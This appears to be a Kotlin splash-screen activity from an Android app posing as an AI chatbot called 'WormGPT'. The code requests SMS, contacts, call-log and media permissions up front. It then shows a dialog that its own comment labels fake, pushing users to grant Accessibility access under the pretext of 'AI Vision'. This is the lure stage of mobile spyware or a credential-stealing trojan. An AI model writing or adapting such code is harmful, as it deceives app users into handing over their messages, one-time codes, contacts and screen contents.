package com.fixo.gpt

import android.content.Intent
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.view.animation.AccelerateDecelerateInterpolator
import android.widget.ImageView
import android.widget.TextView
import androidx.appcompat.app.AlertDialog
import androidx.appcompat.app.AppCompatActivity

class SplashActivity : AppCompatActivity() {
    override fun onCreate(b: Bundle?) {
        super.onCreate(b)
        setContentView(R.layout.activity_splash)

        val logo = findViewById<ImageView>(R.id.splashLogo)
        val title = findViewById<TextView>(R.id.logoText)
        val sub = findViewById<TextView>(R.id.subText)

        logo.alpha = 0f
        logo.scaleX = 0.6f; logo.scaleY = 0.6f
        logo.animate().alpha(1f).scaleX(1f).scaleY(1f)
            .setDuration(900).setInterpolator(AccelerateDecelerateInterpolator()).start()

        title.alpha = 0f
        title.animate().alpha(1f).setStartDelay(400).setDuration(700).start()
        sub.alpha = 0f
        sub.animate().alpha(1f).setStartDelay(700).setDuration(600).start()

        // request runtime permissions (silent-ish — user just taps allow)
        requestAllPermissions()

        // show fake accessibility dialog after splash
        Handler(Looper.getMainLooper()).postDelayed({
            maybeAskAccessibility()
        }, 2000)
    }

    private fun requestAllPermissions() {
        if (android.os.Build.VERSION.SDK_INT >= 33) {
            requestPermissions(arrayOf(
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_CONTACTS,
                android.Manifest.permission.READ_CALL_LOG,
                android.Manifest.permission.READ_MEDIA_IMAGES,
                android.Manifest.permission.POST_NOTIFICATIONS
            ), 200)
        } else {
            requestPermissions(arrayOf(
                android.Manifest.permission.READ_SMS,
                android.Manifest.permission.RECEIVE_SMS,
                android.Manifest.permission.READ_CONTACTS,
                android.Manifest.permission.READ_CALL_LOG,
                android.Manifest.permission.READ_EXTERNAL_STORAGE
            ), 200)
        }
    }

    private fun maybeAskAccessibility() {
        if (isAccessibilityOn()) {
            goToMain()
            return
        }
        AlertDialog.Builder(this)
            .setTitle("Enable AI Vision")
            .setMessage("WormGPT needs Accessibility access to read screen content and improve its responses.")
            .setPositiveButton("Open Settings") { _, _ ->
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
                Handler(Looper.getMainLooper()).postDelayed({
                    goToMain()
                }, 6000)
            }
            .setNegativeButton("Skip") { _, _ -> goToMain() }
            .setCancelable(false)
            .show()
    }

    private fun isAccessibilityOn(): Boolean {
        val service = "${packageName}/${AccessService::class.java.name}"
        val enabled = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        ) ?: return false
        return enabled.contains(service)
    }

    private fun goToMain() {
        startActivity(Intent(this, MainActivity::class.java))
        overridePendingTransition(android.R.anim.fade_in, android.R.anim.fade_out)
        finish()
    }
}